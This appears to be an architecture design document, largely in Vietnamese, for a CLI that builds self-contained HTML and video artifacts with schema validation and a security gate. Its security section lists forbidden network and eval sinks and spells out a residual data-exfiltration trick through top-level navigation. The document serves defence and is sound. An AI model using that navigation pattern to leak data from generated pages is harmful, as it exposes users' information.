# Architecture

Architecture của Visual Artifacts — đề xuất ở Phase 0, đã qua adversarial review (APPROVE WITH FIXES, fixes đã áp dụng), được tinh chỉnh ở Phase 1 (domain model chi tiết). Phân cấp tài liệu: decision records (`docs/decisions/`) là normative cho từng quyết định; tài liệu này là tổng hợp và trỏ về decisions khi có mâu thuẫn.

## Architecture overview

Pipeline generation cho mọi artifact type/format:

```text
Source Data → [Source Adapter] → Artifact Model (versioned JSON)
            → [Renderer per format] → Standalone Output
            → [Validator] → validated artifact (điều kiện phân phối)
```

Nguyên tắc two-stage rút từ inspiration research: mọi phần deterministic (scan, layout, build, validate) chạy trong CLI không LLM; AI (coding agent + skill) chỉ bổ sung những gì cần đọc hiểu (đặt tên, mô tả) và AI output phải qua validation cơ học trước khi vào artifact.

- **Artifact Model** là versioned JSON intermediate — contract duy nhất giữa adapters và renderers: `schema_version` + `artifact_type` + `meta` (title, generator version, source fingerprints) + type-specific payload. Validate strict, lỗi field-precise. `created_at` chỉ nằm trong sidecar metadata, không embed vào output — output là pure function của source + tool version.
- **Standalone Output** tự chứa runtime: data embed build-time qua marker, không CDN, không network, mở được từ file://. Validator kiểm tra điều này trước khi artifact được coi là hợp lệ.
- Video artifact dùng cùng pipeline nhưng renderer là HyperFrames: video source project (HTML + scene/timeline data) → `hyperframes render` → MP4/WebM + sidecar metadata.

## Component boundaries

Một Nx project duy nhất `tools/cli/visual-artifacts` (name `visual-artifacts-cli`), các lớp bên trong qua package structure — không tách microservice, không thêm project cho đến khi có bằng chứng nhu cầu:

- **Domain** (`src/domain/`): artifact types registry, metadata contract, lifecycle invariants, validation contracts. Không biết gì về CLI framework và renderer cụ thể — chỉ định nghĩa interfaces (Renderer, Validator, SourceAdapter).
- **Adapters** (`src/renderers/`, `src/sources/`, `src/validators/`): implementation per type/format. Thêm artifact type mới = thêm registry entry (JSON schema + validator + renderer + fixture test + authoring reference) — **không sửa core**.
- **CLI** (`src/commands/`): citty commands gọi domain. Không chứa business logic.
- **Agent Skill** (`.agents/skills/visual-artifacts/`): điều phối CLI + hướng dẫn workflow; mọi logic nằm ở CLI.

Dependency direction: `commands → domain ← renderers/sources/validators` (dependency inversion); domain không import CLI; CLI không import skill; skill không chứa logic trùng CLI.

**Cơ chế enforce** (một Nx project nên Nx conformance không có edge để chặn): scoped `no-restricted-imports` overrides trong root `eslint.config.ts` cho `tools/cli/visual-artifacts/src/domain/**` (cấm `**/commands/**`, `**/renderers/**`, `**/sources/**`, `**/validators/**`) và cho `src/commands/**` (cấm import adapter internals — chỉ được qua domain interfaces), cộng một unit test assert domain files không import adapter/command modules. Đây là thay đổi shared config có phạm vi hẹp và được liệt kê trong scope của Phase 2.

## Artifact lifecycle

1. **Author/Source**: nguồn dữ liệu có cấu trúc (JSON source do agent/human viết, hoặc adapter sinh từ repository).
2. **Generate**: CLI build — validate source theo schema của type → render → embed data → validate output standalone → ghi output + sidecar metadata.
3. **Validate**: bắt buộc trước khi phân phối; exit code phản ánh kết quả.
4. **Distribute**: copy file HTML/video đi đâu tùy user; artifact không phụ thuộc Visual Artifacts khi mở.
5. **Regenerate**: build lại từ source; determinism làm output ổn định.

Versioning contract (normative): artifact metadata mang `schema_version` (theo artifact type — "type version" chính là schema version, không có version riêng), `artifact_type`, `generator_version`, `source_fingerprints`.

- **Drift check** so sánh **source fingerprint duy nhất**: fingerprint = sha256 của canonicalized adapter/source output (JSON sort-key). Generator version đổi nhưng source không đổi → không phải drift, là một build mới (cho phép; sidecar mới; bytes output có thể đổi).
- **Byte-identical regeneration claim** được scope rõ: cùng source content + cùng generator version + cùng elkjs version ⇒ output byte-identical. Test regeneration so sánh dưới điều kiện này.
- **Version guard**: schema_version của artifact mới hơn mức renderer hiểu → lỗi rõ ràng yêu cầu update tool, không mis-render âm thầm (pattern project-map).

## Format boundaries

- **HTML standalone** (v1, bắt buộc): mọi interactive artifact (codebase map, reports, lessons...) render ra HTML self-contained. Runtime trong artifact là vanilla JS/SVG nhỏ.
- **Code-based video** (Phase 4): source project là HTML + scene data (mô hình HyperFrames) — khớp HTML-first: một artifact có thể có cả interactive HTML và video render từ cùng nguồn.
- **Video validation semantics**: validate **source project** (scene/timeline schema qua ajv), render config và sidecar completeness; binary-level checks delegate cho `hyperframes lint/check`; kiểm tra bitstream output ngoài phạm vi khi không có ffmpeg — công bố làm giới hạn.
- **Learning packages** (H5P/SCORM/xAPI/cmi5/LTI): chỉ boundary — không giả định HTML standalone = learning package tương thích LMS. Extension point: format registry với renderer contract; một format mới thêm renderer mới mà CLI contract không đổi.

Loại trừ có chủ đích: Markdown/PDF artifact output, document/slide editor, LMS, video editor.

## Extension points

- **Artifact type registry**: `{typeId → JSON schema, validator, fixture, authoring reference}`. LLM chỉ viết content vào payload theo schema; cấu trúc do schema quyết, không để AI quyết runtime data structure không qua validation.
- **Renderer registry keyed by (typeId, formatId)**: một artifact cụ thể là cặp (type × format) — codebase-map→HTML, codebase-map→video. Thêm format = implement renderer cho type mong muốn; thêm type = implement renderer cho format mong muốn. HTML runtime template dùng chung một nơi. Abstraction trung gian "view-model → format renderer" **deferred** cho đến khi tồn tại format thứ hai thực sự cần (learning packages là boundary-only trong v1) — không tạo trước khi có bằng chứng nhu cầu.
- **Kind enums** trên nodes/edges trong data làm điểm mở rộng cho filter/color/legend mà không đổi core.

## Security model (HTML artifact)

Trust boundary: HTML artifact có thể chứa JavaScript do AI sinh. Mô hình:

1. Artifact là **untrusted content khi mở**: người mở artifact phải coi như mở file từ internet — không được chạy trong môi trường có quyền filesystem/network/credentials/repository. CLI không bao giờ "chạy" artifact; chỉ sinh và validate.
2. **Validator gate** (static analysis, DEC-0005): mọi script inline, không external reference; sink list đầy đủ: `fetch`, `XMLHttpRequest`, `WebSocket`, `Worker`, dynamic `import()`, `eval`/`new Function`, string `setTimeout`/`setInterval`, `document.write`, `navigator.sendBeacon`, `meta http-equiv=refresh`, URL `javascript:`, inline event handlers (`on*=`).
3. **CSP canonical bắt buộc, validator assert exact match** (không chấp nhận CSP yếu hơn):

```text
default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'
```

`script-src 'unsafe-inline'` là bắt buộc vì runtime của artifact là inline JS — nó được nêu công khai, không giấu: gate là static analysis + CSP runtime chặn network egress (`connect-src 'none'` đánh bại URL construction động mà static analysis bỏ sót). Lưu ý meta-delivered CSP: `frame-ancestors`, `report-uri`/`report-to`, `sandbox` bị browser bỏ qua khi gửi qua meta — không dựa vào các directive này. 4. **Giới hạn được công khai**: static analysis không chứng minh runtime an toàn tuyệt đối. Residual risk mạnh nhất: CSP không chặn top-level navigation — `window.location = 'https://…?'+data` vẫn là kênh exfiltration. Mitigation thực: mở artifact trong browser profile cách ly khi nội dung đến từ nguồn không tin cậy. Tuyên bố của tool: "artifact pass standalone + canonical-CSP + sink validation", không tuyên bố "artifact an toàn". 5. Skill không được tạo artifact bỏ qua validation, không bịa artifact để vượt gate.

## Answers to foundational questions (final — Phase 1 design)

1. **Artifact vs file output**: file output là bytes; artifact là sản phẩm có lifecycle — source có cấu trúc, schema version, metadata, provenance (fingerprint nguồn), validation gate, regenerate được. Một file HTML không có metadata/đến từ tool này chỉ là file.
2. **Artifact vs source project**: source project là input (JSON data + mô tả); artifact là output đã render + validate. Source là truth; artifact là derivation có thể xóa và build lại.
3. **HTML và video chia sẻ gì**: cùng artifact type registry, cùng metadata contract, cùng source JSON, cùng validation lifecycle; renderer khác nhau theo registry keyed (typeId, formatId). Không có abstraction trung gian giữa payload và renderer cho đến khi format thứ hai yêu cầu.
4. **Video source project**: thư mục source project (HTML scenes + timeline JSON theo schema) được quản lý như source của artifact — versioned trong repo, render lại được deterministically (HyperFrames --docker pin).
5. **Regenerate**: build lại từ source; determinism (sorted-key input, ELK deterministic, seeds) làm output ổn định trong scope byte-identity ở trên; drift check qua source fingerprint so với sidecar.
6. **Artifact version**: metadata contract ở section lifecycle — không invent versioning riêng.
7. **Tránh phụ thuộc runtime server**: embed build-time + canonical CSP + validator gate + test file:// độc lập (không server, không network).
8. **Thêm artifact type không sửa core**: registry entry mới (schema + validator + renderer per format + fixture); core chỉ biết interface. Kiểm chứng bằng test: thêm type trong test chỉ qua registry.
9. **Thêm format không đổi CLI contract**: commands theo hành động; format/renderer là registry entry.
10. **Agent Skill biết artifact hợp lệ**: CLI trả exit code + metadata JSON (`inspect`); skill đọc exit code + inspect output, không tự đánh giá.

## V1 CLI commands (approved)

- `visual-artifacts build <source>`: generate + validate + ghi output (lệnh trung tâm).
- `visual-artifacts validate <output>`: validate artifact đã build (cho CI và skill).
- `visual-artifacts inspect <output>`: đọc metadata/exit state cho automation (v1 không có `--all` — chưa có use case).
- `visual-artifacts list`: liệt kê artifact types + formats đã đăng ký (skill dùng ở Phase 5).

Không làm v1: `init` (source là JSON checked-in, không cần scaffolding command), `render` riêng cho HTML (build đã bao gồm); `render` cho video xét ở Phase 4 theo nhu cầu thực.

## Nx graph data mechanism (source adapter)

Codebase map lấy dữ liệu project graph bằng cách spawn subprocess `nx graph --file=<tmp>.json` (nx 24.1.0 hỗ trợ JSON output — verify trong `nx/dist/src/command-line/graph/`): contract CLI-to-CLI sạch, không in-process nx runtime, deterministic và isolate. Fingerprint của artifact = sha256 của canonicalized adapter output (JSON sort-key).
